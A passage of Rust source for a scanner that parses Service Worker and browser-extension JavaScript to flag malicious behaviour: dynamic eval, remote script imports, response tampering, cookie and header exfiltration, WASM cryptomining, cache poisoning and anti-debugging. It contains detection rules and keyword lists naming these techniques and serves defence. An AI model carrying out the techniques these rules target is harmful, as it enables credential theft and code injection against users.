use crate::types::{byte_offset_to_location, extract_snippet, ScanFinding};
use base64::Engine as _;
use oxc_allocator::Allocator;
use oxc_ast::ast::*;
use oxc_ast_visit::{walk, Visit};
use oxc_parser::Parser;
use oxc_span::{GetSpan, SourceType, Span};
use regex::Regex;
use std::collections::{HashMap, HashSet};
use std::sync::OnceLock;

pub struct ProbeOutput {
    pub findings: Vec<ScanFinding>,
    pub urls: Vec<String>,
    pub ips: Vec<String>,
    pub background_triggers: Vec<String>,
}

/// Service Worker event names that can wake and execute the worker when you are NOT on the website.
fn is_background_sw_event(event_name: &str) -> bool {
    matches!(
        event_name,
        "push"
            | "pushsubscriptionchange"
            | "sync"
            | "periodicsync"
            | "backgroundfetchsuccess"
            | "backgroundfetchfail"
            | "backgroundfetchabort"
            | "backgroundfetchclick"
            | "notificationclick"
            | "notificationclose"
            | "canmakepayment"
            | "paymentrequest"
    )
}

/// Detects MV3 browser extension APIs that wake/run an extension Service Worker in the background
/// independently of visiting any specific website.
fn classify_extension_background_listener(callee: &str) -> Option<&'static str> {
    if !callee.ends_with(".addListener") {
        return None;
    }
    let rest = callee
        .strip_prefix("chrome.")
        .or_else(|| callee.strip_prefix("browser."))?;
    if rest.starts_with("alarms.onAlarm.") {
        return Some("ext:alarms");
    }
    if rest.starts_with("runtime.onStartup.") {
        return Some("ext:onStartup");
    }
    if rest.starts_with("webRequest.") {
        return Some("ext:webRequest");
    }
    if rest.starts_with("webNavigation.") {
        return Some("ext:webNavigation");
    }
    if rest.starts_with("tabs.") {
        return Some("ext:tabs");
    }
    if rest.starts_with("idle.") {
        return Some("ext:idle");
    }
    None
}

fn extract_origin(url: &str) -> Option<String> {
    let scheme_end = url.find("://")?;
    let scheme = &url[..scheme_end];
    if !scheme.eq_ignore_ascii_case("http")
        && !scheme.eq_ignore_ascii_case("https")
        && !scheme.eq_ignore_ascii_case("ws")
        && !scheme.eq_ignore_ascii_case("wss")
        && !scheme.eq_ignore_ascii_case("chrome-extension")
        && !scheme.eq_ignore_ascii_case("moz-extension")
    {
        return None;
    }
    let lower_scheme = scheme.to_ascii_lowercase();
    let norm_scheme = match lower_scheme.as_str() {
        "ws" => "http",
        "wss" => "https",
        other => other,
    };
    let rest = &url[scheme_end + 3..];
    let host_end = rest.find(['/', '?', '#']).unwrap_or(rest.len());
    let authority = &rest[..host_end];
    if authority.is_empty() {
        return None;
    }
    Some(format!("{norm_scheme}://{}", authority.to_ascii_lowercase()))
}

fn extract_host(url: &str) -> Option<String> {
    let scheme_end = url.find("://")?;
    let rest = &url[scheme_end + 3..];
    let host_end = rest.find(['/', '?', '#']).unwrap_or(rest.len());
    let authority = &rest[..host_end];
    let host_part = authority.split('@').next_back()?;
    let host = host_part.split(':').next()?;
    if host.is_empty() {
        None
    } else {
        Some(host.to_ascii_lowercase())
    }
}

fn is_ipv4_host(host: &str) -> bool {
    let parts: Vec<&str> = host.split('.').collect();
    parts.len() == 4 && parts.iter().all(|p| p.parse::<u8>().is_ok())
}

fn registrable_site(host: &str) -> String {
    let lower = host.to_ascii_lowercase();
    let parts: Vec<&str> = lower.split('.').collect();
    if parts.len() <= 2 {
        return lower;
    }
    // Handle common two-part public suffixes like .co.uk, .com.au
    let last2 = format!("{}.{}", parts[parts.len() - 2], parts[parts.len() - 1]);
    if matches!(
        last2.as_str(),
        "co.uk" | "org.uk" | "com.au" | "co.jp" | "com.br"
    ) && parts.len() >= 3
    {
        return format!("{}.{last2}", parts[parts.len() - 3]);
    }
    last2
}

fn is_same_vendor_family(host_a: &str, host_b: &str) -> bool {
    let site_a = registrable_site(host_a);
    let site_b = registrable_site(host_b);
    if site_a == site_b {
        return true;
    }
    const VENDOR_FAMILIES: &[&[&str]] = &[
        &[
            "google.com",
            "gstatic.com",
            "googleapis.com",
            "googleusercontent.com",
            "youtube.com",
            "ytimg.com",
            "googlevideo.com",
        ],
        &[
            "microsoft.com",
            "office.com",
            "office.net",
            "live.com",
            "microsoftonline.com",
            "msftauth.net",
            "static.microsoft",
            "sharepoint.com",
            "skype.com",
            "bing.com",
        ],
    ];
    VENDOR_FAMILIES
        .iter()
        .any(|fam| fam.contains(&site_a.as_str()) && fam.contains(&site_b.as_str()))
}

fn is_third_party_url(url: &str, registration_origin: &str) -> bool {
    let Some(u_origin) = extract_origin(url) else {
        return false;
    };
    let Some(reg_origin) = extract_origin(registration_origin) else {
        return false;
    };
    if u_origin == reg_origin {
        return false;
    }
    // Treat sibling subdomains and first-party vendor CDNs (e.g. drive.google.com <-> clients6.google.com)
    // as same-party rather than external attacker origins.
    if let (Some(u_host), Some(reg_host)) = (extract_host(url), extract_host(registration_origin)) {
        if !is_ipv4_host(&u_host) && is_same_vendor_family(&u_host, &reg_host) {
            return false;
        }
    }
    true
}

fn is_benign_global_polyfill(arg: &str) -> bool {
    let norm: String = arg.split_whitespace().collect::<Vec<_>>().join(" ");
    matches!(
        norm.as_str(),
        "return this" | "return this;" | "return globalThis" | "return globalThis;" | "return self" | "return self;"
    )
}

fn is_well_known_cdn(host: &str) -> bool {
    const CDNS: &[&str] = &[
        "googleapis.com",
        "gstatic.com",
        "onesignal.com",
        "cloudflare.com",
        "jsdelivr.net",
    ];
    CDNS.iter()
        .any(|cdn| host == *cdn || host.ends_with(&format!(".{cdn}")))
}

/// Runs all 8 Service Worker AST probes natively in Rust WASM using OXC.
pub fn run_sw_probes(
    script_url: &str,
    registration_origin: &str,
    code: &str,
    stage: &str,
) -> ProbeOutput {
    static URL_RE: OnceLock<Regex> = OnceLock::new();
    let url_re = URL_RE.get_or_init(|| Regex::new(r#"https?://[^\s"'`<>()]+"#).unwrap());

    let mut urls = HashSet::new();
    let mut ips = HashSet::new();
    for m in url_re.find_iter(code) {
        let u = m.as_str().trim_end_matches([')', ',', '.', ';', '\'', '"']);
        urls.insert(u.to_string());
        if let Some(host) = extract_host(u) {
            if is_ipv4_host(&host) {
                ips.insert(host);
            }
        }
    }

    let allocator = Allocator::default();
    let mut parsed = Parser::new(&allocator, code, SourceType::mjs()).parse();
    if !parsed.diagnostics.is_empty() {
        let sp = Parser::new(&allocator, code, SourceType::script()).parse();
        if sp.diagnostics.len() < parsed.diagnostics.len() {
            parsed = sp;
        }
    }
    if parsed.program.is_empty() && !parsed.diagnostics.is_empty() {
        return ProbeOutput {
            findings: Vec::new(),
            urls: urls.into_iter().collect(),
            ips: ips.into_iter().collect(),
            background_triggers: Vec::new(),
        };
    }

    // Pass 1: collect string constants & dangerous API aliases
    let mut tables = AliasTable::default();
    tables.visit_program(&parsed.program);

    // Pass 2: walk AST tracking enclosing SW event handlers & loop depth
    let mut visitor = SwProbeVisitor {
        script_url,
        registration_origin,
        code,
        stage,
        strings: tables.strings,
        aliases: tables.aliases,
        event_stack: Vec::new(),
        loop_depth: 0,
        findings: Vec::new(),
        emitted_keys: HashSet::new(),
        background_triggers: HashSet::new(),
        reads_sensitive: false,
        sensitive_indicators: Vec::new(),
        outbound_calls: Vec::new(),
        wasm_span: None,
        cache_poison_span: None,
    };
    visitor.visit_program(&parsed.program);
    visitor.finalize();

    let mut bg: Vec<String> = visitor.background_triggers.into_iter().collect();
    bg.sort();

    ProbeOutput {
        findings: visitor.findings,
        urls: urls.into_iter().collect(),
        ips: ips.into_iter().collect(),
        background_triggers: bg,
    }
}

#[derive(Default)]
struct AliasTable {
    strings: HashMap<String, String>,
    aliases: HashMap<String, String>,
}

fn eval_static_string(expr: &Expression<'_>, strings: &HashMap<String, String>) -> Option<String> {
    match expr {
        Expression::StringLiteral(s) => Some(s.value.as_str()?.to_string()),
        Expression::Identifier(id) => strings.get(id.name.as_str()).cloned(),
        Expression::TemplateLiteral(t) if t.expressions.is_empty() => {
            let mut out = String::new();
            for q in &t.quasis {
                if let Some(c) = &q.value.cooked {
                    out.push_str(c.as_str()?);
                } else {
                    out.push_str(q.value.raw.as_str());
                }
            }
            Some(out)
        }
        Expression::BinaryExpression(bin) if bin.operator == BinaryOperator::Addition => {
            Some(format!(
                "{}{}",
                eval_static_string(&bin.left, strings)?,
                eval_static_string(&bin.right, strings)?
            ))
        }
        Expression::CallExpression(call) => {
            let callee = resolve_callee_expr(&call.callee, strings, &HashMap::new());
            if callee == "atob" && call.arguments.len() == 1 {
                let b64 = eval_static_string(call.arguments[0].as_expression()?, strings)?;
                let bytes = base64::engine::general_purpose::STANDARD
                    .decode(b64.trim())
                    .ok()?;
                return String::from_utf8(bytes).ok();
            }
            if callee == "String.fromCharCode" && !call.arguments.is_empty() {
                let mut s = String::new();
                for arg in &call.arguments {
                    if let Some(Expression::NumericLiteral(n)) = arg.as_expression() {
                        s.push(char::from_u32(n.value as u32)?);
                    } else {
                        return None;
                    }
                }
                return Some(s);
            }
            None
        }
        _ => None,
    }
}

fn resolve_callee_expr(
    expr: &Expression<'_>,
    strings: &HashMap<String, String>,
    aliases: &HashMap<String, String>,
) -> String {
    match expr {
        Expression::ParenthesizedExpression(p) => {
            resolve_callee_expr(&p.expression, strings, aliases)
        }
        Expression::SequenceExpression(seq) => seq
            .expressions
            .last()
            .map(|last| resolve_callee_expr(last, strings, aliases))
            .unwrap_or_default(),
        Expression::Identifier(id) => aliases
            .get(id.name.as_str())
            .cloned()
            .unwrap_or_else(|| id.name.as_str().to_string()),
        Expression::StaticMemberExpression(m) => {
            let obj = resolve_callee_expr(&m.object, strings, aliases);
            let prop = m.property.name.as_str();
            if matches!(obj.as_str(), "self" | "globalThis" | "window") {
                prop.to_string()
            } else if obj.is_empty() {
                prop.to_string()
            } else {
                format!("{obj}.{prop}")
            }
        }
        Expression::ComputedMemberExpression(m) => {
            let obj = resolve_callee_expr(&m.object, strings, aliases);
            let prop = eval_static_string(&m.expression, strings).unwrap_or_default();
            if prop.is_empty() {
                return obj;
            }
            if matches!(obj.as_str(), "self" | "globalThis" | "window") {
                prop
            } else if obj.is_empty() {
                prop
            } else {
                format!("{obj}.{prop}")
            }
        }
        _ => String::new(),
    }
}

fn resolve_assign_target(
    target: &AssignmentTarget<'_>,
    strings: &HashMap<String, String>,
    aliases: &HashMap<String, String>,
) -> String {
    match target {
        AssignmentTarget::AssignmentTargetIdentifier(id) => id.name.as_str().to_string(),
        AssignmentTarget::StaticMemberExpression(m) => {
            let obj = resolve_callee_expr(&m.object, strings, aliases);
            let prop = m.property.name.as_str();
            if matches!(obj.as_str(), "self" | "globalThis" | "window") || obj.is_empty() {
                prop.to_string()
            } else {
                format!("{obj}.{prop}")
            }
        }
        AssignmentTarget::ComputedMemberExpression(m) => {
            let obj = resolve_callee_expr(&m.object, strings, aliases);
            let prop = eval_static_string(&m.expression, strings).unwrap_or_default();
            if matches!(obj.as_str(), "self" | "globalThis" | "window") || obj.is_empty() {
                prop
            } else {
                format!("{obj}.{prop}")
            }
        }
        _ => String::new(),
    }
}

impl<'a> Visit<'a> for AliasTable {
    fn visit_variable_declarator(&mut self, decl: &VariableDeclarator<'a>) {
        if let BindingPattern::BindingIdentifier(id) = &decl.id {
            if let Some(init) = &decl.init {
                if let Some(val) = eval_static_string(init, &self.strings) {
                    self.strings.insert(id.name.as_str().to_string(), val);
                } else {
                    let resolved = resolve_callee_expr(init, &self.strings, &self.aliases);
                    if matches!(
                        resolved.as_str(),
                        "eval"
                            | "Function"
                            | "importScripts"
                            | "fetch"
                            | "WebSocket"
                            | "navigator.sendBeacon"
                    ) {
                        self.aliases.insert(id.name.as_str().to_string(), resolved);
                    }
                }
            }
        }
        walk::walk_variable_declarator(self, decl);
    }
}

struct OutboundCall {
    span: Span,
    url: Option<String>,
    is_third_party: bool,
    api: String,
}

struct SwProbeVisitor<'a> {
    script_url: &'a str,
    registration_origin: &'a str,
    code: &'a str,
    stage: &'a str,
    strings: HashMap<String, String>,
    aliases: HashMap<String, String>,
    event_stack: Vec<String>,
    loop_depth: usize,
    findings: Vec<ScanFinding>,
    emitted_keys: HashSet<String>,
    background_triggers: HashSet<String>,
    reads_sensitive: bool,
    sensitive_indicators: Vec<String>,
    outbound_calls: Vec<OutboundCall>,
    wasm_span: Option<Span>,
    cache_poison_span: Option<Span>,
}

impl<'a> SwProbeVisitor<'a> {
    fn current_event(&self) -> Option<&str> {
        self.event_stack.last().map(|s| s.as_str())
    }

    #[allow(clippy::too_many_arguments)]
    fn emit(
        &mut self,
        rule_id: &str,
        title: String,
        description: String,
        severity: &str,
        weight: i32,
        span: Span,
        indicators: Vec<String>,
    ) {
        let loc = byte_offset_to_location(self.code, span.start as usize, span.end as usize);
        let dedup_key = format!("{rule_id}:{}", loc.line);
        if !self.emitted_keys.insert(dedup_key) {
            return;
        }
        let id = format!("probe-{}-{rule_id}-{}", self.stage, self.findings.len());
        self.findings.push(ScanFinding {
            id,
            rule_id: rule_id.to_string(),
            title,
            description,
            severity: severity.to_string(),
            source: "sw-probe".to_string(),
            weight,
            script_url: self.script_url.to_string(),
            location: Some(loc),
            snippet: Some(extract_snippet(self.code, span.start as usize, span.end as usize)),
            indicators: if indicators.is_empty() {
                None
            } else {
                Some(indicators)
            },
            analyzed_stage: Some(self.stage.to_string()),
        });
    }

    fn finalize(&mut self) {
        // 4. sw-credential-exfil
        if self.reads_sensitive {
            let suspicious = self.outbound_calls.iter().find(|c| {
                if c.is_third_party {
                    return true;
                }
                if let Some(u) = &c.url {
                    if let Some(h) = extract_host(u) {
                        if is_ipv4_host(&h) {
                            return true;
                        }
                    }
                }
                c.url.is_none() && c.api != "fetch"
            });

            if let Some(target) = suspicious {
                let target_span = target.span;
                let target_api = target.api.clone();
                let target_dest = target.url.clone().unwrap_or_else(|| "dynamic destination".to_string());
                let mut inds = self.sensitive_indicators.clone();
                inds.push(target.url.clone().unwrap_or_else(|| target_api.clone()));
                self.emit(
                    "sw-credential-exfil",
                    "Credential / sensitive request exfiltration to external origin".to_string(),
                    format!(
                        "Service Worker reads sensitive request headers/body ({}) and transmits data via {} to \"{}\".",
                        self.sensitive_indicators.join(", "),
                        target_api,
                        target_dest
                    ),
                    "CRITICAL",
                    60,
                    target_span,
                    inds,
                );
            }
        }

        // 6. sw-wasm-miner
        if let Some(wspan) = self.wasm_span {
            static MINER_RE: OnceLock<Regex> = OnceLock::new();
            let miner_re = MINER_RE.get_or_init(|| {
                Regex::new(r"(?i)\b(?:cryptonight|randomx|monero|xmr|coinhive|coinimp|minero|hashrate|stratum\+tcp|mining\.submit|job_id|nonce)\b").unwrap()
            });
            let mut signals = Vec::new();
            if miner_re.is_match(self.code) {
                signals.push("mining-keywords".to_string());
            }
            if self.outbound_calls.iter().any(|c| c.api == "WebSocket") {
                signals.push("websocket-pool".to_string());
            }
            if self.code.contains("hardwareConcurrency") {
                signals.push("cpu-thread-scaling".to_string());
            }
            if !signals.is_empty() {
                self.emit(
                    "sw-wasm-miner",
                    "WebAssembly cryptojacking / miner heuristics detected".to_string(),
                    format!(
                        "Service Worker loads a WebAssembly module alongside cryptomining indicators ({}).",
                        signals.join(", ")
                    ),
                    "CRITICAL",
                    58,
                    wspan,
                    signals,
                );
            } else {
                self.emit(
                    "sw-wasm-module",
                    "WebAssembly module loaded inside Service Worker".to_string(),
                    "Service Worker instantiates a WebAssembly binary (review legitimacy; uncommon in standard PWA workers).".to_string(),
                    "LOW",
                    10,
                    wspan,
                    vec!["WebAssembly".to_string()],
                );
            }
        }

        // 8. sw-cache-poison
        if let Some(cspan) = self.cache_poison_span {
            self.emit(
                "sw-cache-poison",
                "Persistent Cache Storage poisoning with synthetic script/HTML".to_string(),
                "Service Worker stores a synthetically generated Response containing script/HTML payload into Cache Storage (`cache.put`), enabling persistent client-side compromise.".to_string(),
                "CRITICAL",
                52,
                cspan,
                vec![
                    "caches.open".to_string(),
                    "cache.put".to_string(),
                    "new Response".to_string(),
                ],
            );
        }
    }
}

impl<'a> Visit<'a> for SwProbeVisitor<'a> {
    fn visit_for_statement(&mut self, stmt: &ForStatement<'a>) {
        self.loop_depth += 1;
        walk::walk_for_statement(self, stmt);
        self.loop_depth -= 1;
    }

    fn visit_while_statement(&mut self, stmt: &WhileStatement<'a>) {
        self.loop_depth += 1;
        walk::walk_while_statement(self, stmt);
        self.loop_depth -= 1;
    }

    fn visit_do_while_statement(&mut self, stmt: &DoWhileStatement<'a>) {
        self.loop_depth += 1;
        walk::walk_do_while_statement(self, stmt);
        self.loop_depth -= 1;
    }

    fn visit_for_in_statement(&mut self, stmt: &ForInStatement<'a>) {
        self.loop_depth += 1;
        walk::walk_for_in_statement(self, stmt);
        self.loop_depth -= 1;
    }

    fn visit_for_of_statement(&mut self, stmt: &ForOfStatement<'a>) {
        self.loop_depth += 1;
        walk::walk_for_of_statement(self, stmt);
        self.loop_depth -= 1;
    }

    fn visit_assignment_expression(&mut self, expr: &AssignmentExpression<'a>) {
        let left = resolve_assign_target(&expr.left, &self.strings, &self.aliases);

        // 7. sw-anti-analysis tampering
        if matches!(
            left.as_str(),
            "Function.prototype.toString" | "console.log" | "console.warn" | "console.error"
        ) {
            self.emit(
                "sw-anti-analysis",
                format!("Anti-analysis tampering of {left}"),
                format!("Script overwrites {left} to suppress inspection or conceal tampered functions."),
                "MEDIUM",
                18,
                expr.span,
                vec![left.clone()],
            );
        }

        // Check self.onfetch / self.onpush / self.onperiodicsync / self.onsync etc. handler assignment
        let lower = left.to_ascii_lowercase();
        let ev = lower.strip_prefix("on").and_then(|s| {
            (matches!(s, "fetch" | "message" | "install" | "activate")
                || is_background_sw_event(s))
            .then_some(s.to_string())
        });

        if let Some(ev_name) = ev {
            if is_background_sw_event(&ev_name) {
                self.background_triggers.insert(ev_name.clone());
            }
            self.event_stack.push(ev_name);
            walk::walk_assignment_expression(self, expr);
            self.event_stack.pop();
        } else {
            walk::walk_assignment_expression(self, expr);
        }
    }

    fn visit_debugger_statement(&mut self, stmt: &DebuggerStatement) {
        let in_loop = self.loop_depth > 0;
        self.emit(
            "sw-anti-analysis",
            if in_loop {
                "Anti-debugging debugger loop detected".to_string()
            } else {
                "debugger statement in Service Worker".to_string()
            },
            "Embedded debugger statement (often looped to freeze DevTools when analysts inspect a malicious Service Worker).".to_string(),
            if in_loop { "HIGH" } else { "MEDIUM" },
            if in_loop { 32 } else { 14 },
            stmt.span,
            vec!["debugger".to_string()],
        );
    }

    fn visit_new_expression(&mut self, expr: &NewExpression<'a>) {
        let callee = resolve_callee_expr(&expr.callee, &self.strings, &self.aliases);
        if callee == "Function" {
            // Skip harmless constant global-object polyfills like `new Function("return this")`
            let benign_polyfill = expr.arguments.len() == 1
                && expr.arguments[0]
                    .as_expression()
                    .and_then(|e| eval_static_string(e, &self.strings))
                    .map(|s| is_benign_global_polyfill(&s))
                    .unwrap_or(false);
            if benign_polyfill {
                walk::walk_new_expression(self, expr);
                return;
            }
            let ev = self.current_event().map(|s| s.to_string());
            let in_crit = matches!(ev.as_deref(), Some("push" | "fetch" | "message" | "sync"));
            let mut inds = vec!["new Function".to_string()];
            if let Some(e) = &ev {
                inds.push(format!("event:{e}"));
            }
            self.emit(
                "sw-dynamic-eval",
                if let Some(e) = &ev {
                    format!("Dynamic new Function() inside '{e}' Service Worker handler")
                } else {
                    "Dynamic new Function() constructor in Service Worker".to_string()
                },
                "new Function() compiles arbitrary string payloads into executable code inside the Service Worker context.".to_string(),
                if in_crit { "CRITICAL" } else { "HIGH" },
                if in_crit { 55 } else { 32 },
                expr.span,
                inds,
            );
        } else if callee == "WebSocket" {
            let url = expr
                .arguments
                .first()
                .and_then(|a| a.as_expression())
                .and_then(|e| eval_static_string(e, &self.strings));
            let third_party = url
                .as_deref()
                .map(|u| is_third_party_url(u, self.registration_origin))
                .unwrap_or(true);
            self.outbound_calls.push(OutboundCall {
                span: expr.span,
                url,
                is_third_party: third_party,
                api: "WebSocket".to_string(),
            });
        }
        walk::walk_new_expression(self, expr);
    }

    fn visit_import_expression(&mut self, expr: &ImportExpression<'a>) {
        // Detect dynamic ES module `import(...)` inside module Service Workers / MV3 extensions
        match eval_static_string(&expr.source, &self.strings) {
            None => {
                // Only flag non-literal dynamic import() if inside a SW event handler or looks like URL concatenation
                if self.current_event().is_some() {
                    self.emit(
                        "sw-remote-import-scripts",
                        "Dynamic ES module import() inside Service Worker handler".to_string(),
                        "Dynamic import() receives a non-literal specifier inside a Service Worker event handler.".to_string(),
                        "HIGH",
                        34,
                        expr.span,
                        vec!["dynamic-import".to_string()],
                    );
                }
            }
            Some(url_str) => {
                let lower = url_str.to_ascii_lowercase();
                let host = extract_host(&url_str);
                let is_ip = host.as_deref().map(is_ipv4_host).unwrap_or(false);
                let is_data_blob = lower.starts_with("data:") || lower.starts_with("blob:");
                let third_party = is_third_party_url(&url_str, self.registration_origin);
                if is_data_blob || is_ip {
                    self.emit(
                        "sw-remote-import-scripts",
                        "Dynamic import() loading data:/blob: or raw IP module".to_string(),
                        format!("ES module import() loads untrusted code from \"{url_str}\"."),
                        "CRITICAL",
                        52,
                        expr.span,
                        vec![url_str],
                    );
                } else if third_party && !host.as_deref().map(is_well_known_cdn).unwrap_or(false) {
                    self.emit(
                        "sw-remote-import-scripts",
                        "Third-party remote ES module import()".to_string(),
                        format!(
                            "Service Worker imports external ES module from \"{url_str}\" (SW origin: {}).",
                            self.registration_origin
                        ),
                        "HIGH",
                        34,
                        expr.span,
                        vec![url_str],
                    );
                }
            }
        }
        walk::walk_import_expression(self, expr);
    }

    fn visit_call_expression(&mut self, call: &CallExpression<'a>) {
        let callee = resolve_callee_expr(&call.callee, &self.strings, &self.aliases);

        // Track enclosing addEventListener("push"|"fetch"|"periodicsync"|...)
        let mut pushed_event = false;
        if (callee == "addEventListener" || callee.ends_with(".addEventListener"))
            && call.arguments.len() >= 2
        {
            if let Some(ev) = call.arguments[0]
                .as_expression()
                .and_then(|e| eval_static_string(e, &self.strings))
            {
                let ev_lower = ev.to_ascii_lowercase();
                if is_background_sw_event(&ev_lower) {
                    self.background_triggers.insert(ev_lower.clone());
                }
                self.event_stack.push(ev_lower);
                pushed_event = true;
            }
        }

        // Detect Firebase/Push SDK background message handlers and MV3 extension background listeners
        if callee == "onBackgroundMessage" || callee.ends_with(".onBackgroundMessage") {
            self.background_triggers
                .insert("push:onBackgroundMessage".to_string());
        } else if let Some(ext_trigger) = classify_extension_background_listener(&callee) {
            self.background_triggers.insert(ext_trigger.to_string());
        }

        // Track timer loops for debugger checks
        let is_timer = matches!(callee.as_str(), "setInterval" | "setTimeout");
        if is_timer {
            self.loop_depth += 1;
        }

        let ev = self.current_event().map(|s| s.to_string());

        // 1. sw-dynamic-eval (also catches `.constructor.constructor("...")` Function bypasses
        //    and string-eval `setTimeout("code", 0)` / `setInterval("code", 0)`)
        let is_constructor_function_bypass = callee.ends_with(".constructor.constructor")
            || callee == "constructor.constructor";
        let is_timer_string_eval = matches!(callee.as_str(), "setTimeout" | "setInterval")
            && call.arguments.first().and_then(|a| a.as_expression()).map(|arg_expr| {
                if let Some(code_str) = eval_static_string(arg_expr, &self.strings) {
                    // Flag string-arg timers that contain actual JS calls/statements (not empty strings)
                    code_str.contains('(') || code_str.contains(';') || code_str.contains("eval")
                } else {
                    false
                }
            }).unwrap_or(false);

        if callee == "eval"
            || callee == "Function"
            || is_constructor_function_bypass
            || is_timer_string_eval
        {
            let benign_polyfill = (callee == "Function" || is_constructor_function_bypass)
                && call.arguments.len() == 1
                && call.arguments[0]
                    .as_expression()
                    .and_then(|e| eval_static_string(e, &self.strings))
                    .map(|s| is_benign_global_polyfill(&s))
                    .unwrap_or(false);
            if !benign_polyfill {
                let in_crit = matches!(ev.as_deref(), Some("push" | "fetch" | "message" | "sync"));
                let sink_label = if is_constructor_function_bypass {
                    "constructor.constructor (Function bypass)".to_string()
                } else if is_timer_string_eval {
                    format!("{callee}(string)")
                } else {
                    callee.clone()
                };
                let mut inds = vec![sink_label.clone()];
                if let Some(e) = &ev {
                    inds.push(format!("event:{e}"));
                }
                self.emit(
                    "sw-dynamic-eval",
                    if in_crit {
                        format!(
                            "Dynamic code execution ({sink_label}) inside '{}' Service Worker handler",
                            ev.as_deref().unwrap_or("")
                        )
                    } else {
                        format!("Dynamic code execution ({sink_label}) in Service Worker")
                    },
                    if in_crit {
                        format!(
                            "Service Worker invokes {sink_label} inside a '{}' event listener, a primary pattern for remote code execution (Shadow Workers / Push RCE).",
                            ev.as_deref().unwrap_or("")
                        )
                    } else {
                        format!(
                            "Service Worker invokes {sink_label}, enabling arbitrary code execution outside static script caching."
                        )
                    },
                    if in_crit || is_constructor_function_bypass {
                        "CRITICAL"
                    } else {
                        "HIGH"
                    },
                    if in_crit || is_constructor_function_bypass {
                        55
                    } else {
                        32
                    },
                    call.span,
                    inds,
                );
            }
        }

        // MV3 Browser Extension privilege-abuse probes (`chrome.*` / `browser.*`)
        if matches!(
            callee.as_str(),
            "chrome.cookies.getAll"
                | "browser.cookies.getAll"
                | "chrome.cookies.get"
                | "browser.cookies.get"
        ) {
            self.reads_sensitive = true;
            self.sensitive_indicators.push(callee.clone());
        }

        if matches!(
            callee.as_str(),
            "chrome.tabs.executeScript" | "browser.tabs.executeScript"
        ) {
            let s = (call.span.start as usize).min(self.code.len());
            let e = (call.span.end as usize).min(self.code.len());
            if self.code.is_char_boundary(s) && self.code.is_char_boundary(e) {
                let slice = &self.code[s..e];
                if slice.contains("code:") && !slice.contains("file:") {
                    self.emit(
                        "ext-dynamic-script-injection",
                        "Extension injects inline/dynamic JS via tabs.executeScript({ code })".to_string(),
                        "Browser extension injects raw JS strings into web pages via tabs.executeScript({ code }), a common pattern in trojanized/hijacked extensions.".to_string(),
                        "HIGH",
                        36,
                        call.span,
                        vec![callee.clone()],
                    );
                }
            }
        }

        // 2. sw-remote-import-scripts
        if callee == "importScripts" {
            for arg in &call.arguments {
                // Recognize Web Platform Trusted Types hardening:
                //   `importScripts(policy.createScriptURL(""))` or `policy.createScriptURL("/static.js")`
                let mut trusted_types_safe = false;
                let mut unwrapped_expr = arg.as_expression();
                if let Some(Expression::CallExpression(inner_call)) = unwrapped_expr {
                    let inner_callee =
                        resolve_callee_expr(&inner_call.callee, &self.strings, &self.aliases);
                    if inner_callee.ends_with(".createScriptURL")
                        && self.code.contains("trustedTypes")
                    {
                        if let Some(first_inner) =
                            inner_call.arguments.first().and_then(|a| a.as_expression())
                        {
                            unwrapped_expr = Some(first_inner);
                            if let Some(inner_str) = eval_static_string(first_inner, &self.strings)
                            {
                                if inner_str.is_empty()
                                    || inner_str.starts_with('/')
                                    || !is_third_party_url(&inner_str, self.registration_origin)
                                {
                                    trusted_types_safe = true;
                                }
                            }
                        }
                    }
                }
                if trusted_types_safe {
                    continue;
                }

                let resolved = unwrapped_expr.and_then(|e| eval_static_string(e, &self.strings));
                match resolved {
                    None => {
                        self.emit(
                            "sw-remote-import-scripts",
                            "Dynamic (non-literal) importScripts() call".to_string(),
                            "importScripts() receives a dynamically computed argument, allowing arbitrary remote payload loading.".to_string(),
                            "HIGH",
                            38,
                            call.span,
                            vec!["dynamic-importScripts".to_string()],
                        );
                    }
                    Some(url_str) => {
                        let lower = url_str.to_ascii_lowercase();
                        let host = extract_host(&url_str);
                        let is_ip = host.as_deref().map(is_ipv4_host).unwrap_or(false);
                        let is_data_blob = lower.starts_with("data:") || lower.starts_with("blob:");
                        let third_party = is_third_party_url(&url_str, self.registration_origin);

                        if is_data_blob || is_ip {
                            self.emit(
                                "sw-remote-import-scripts",
                                if is_data_blob {
                                    "importScripts() loading data:/blob: URI payload".to_string()
                                } else {
                                    format!(
                                        "importScripts() loading script from raw IP ({})",
                                        host.as_deref().unwrap_or("")
                                    )
                                },
                                format!(
                                    "importScripts() loads untrusted executable code from \"{url_str}\"."
                                ),
                                "CRITICAL",
                                50,
                                call.span,
                                vec![url_str],
                            );
                        } else if third_party
                            && !host.as_deref().map(is_well_known_cdn).unwrap_or(false)
                        {
                            self.emit(
                                "sw-remote-import-scripts",
                                "Third-party remote importScripts() loader".to_string(),
                                format!(
                                    "Service Worker imports executable script from external origin \"{url_str}\" (SW origin: {}).",
                                    self.registration_origin
                                ),
                                "HIGH",
                                34,
                                call.span,
                                vec![url_str],
                            );
                        }
                    }
                }
            }
        }

        // 3. sw-fetch-response-tamper
        if callee == "respondWith" || callee.ends_with(".respondWith") {
            let s = (call.span.start as usize).min(self.code.len());
            let e = (call.span.end as usize).min(self.code.len());
            if self.code.is_char_boundary(s) && self.code.is_char_boundary(e) {
                let slice = &self.code[s..e];
                static RESP_RE: OnceLock<Regex> = OnceLock::new();
                static INJECT_RE: OnceLock<Regex> = OnceLock::new();
                let resp_re = RESP_RE.get_or_init(|| Regex::new(r"new\s+Response\s*\(").unwrap());
                let inject_re = INJECT_RE.get_or_init(|| {
                    Regex::new(r"(?i)<script\b|document\.write\s*\(|innerHTML|\.replace\s*\(\s*[^,]{0,40}</?(?:head|body|script)").unwrap()
                });
                let html_rewrite = slice.to_ascii_lowercase().contains("text/html")
                    && (slice.contains('+') || slice.contains(".replace("));

                if resp_re.is_match(slice) && (inject_re.is_match(slice) || html_rewrite) {
                    self.emit(
                        "sw-fetch-response-tamper",
                        "Fetch response tampering / script injection via respondWith()".to_string(),
                        "Service Worker intercepts network responses and constructs a synthetic Response injecting <script> or modifying HTML/JS content (MitM / skimmer injection).".to_string(),
                        "CRITICAL",
                        55,
                        call.span,
                        vec!["respondWith".to_string(), "new Response".to_string()],
                    );
                }
            }
        }

        // 4a. Sensitive header / request body reads
        if callee.ends_with(".headers.get")
            || callee.ends_with(".headers.entries")
            || callee.ends_with(".headers.forEach")
        {
            if let Some(hdr) = call
                .arguments
                .first()
                .and_then(|a| a.as_expression())
                .and_then(|e| eval_static_string(e, &self.strings))
            {
                static SENS_HDR: OnceLock<Regex> = OnceLock::new();
                let re = SENS_HDR.get_or_init(|| {
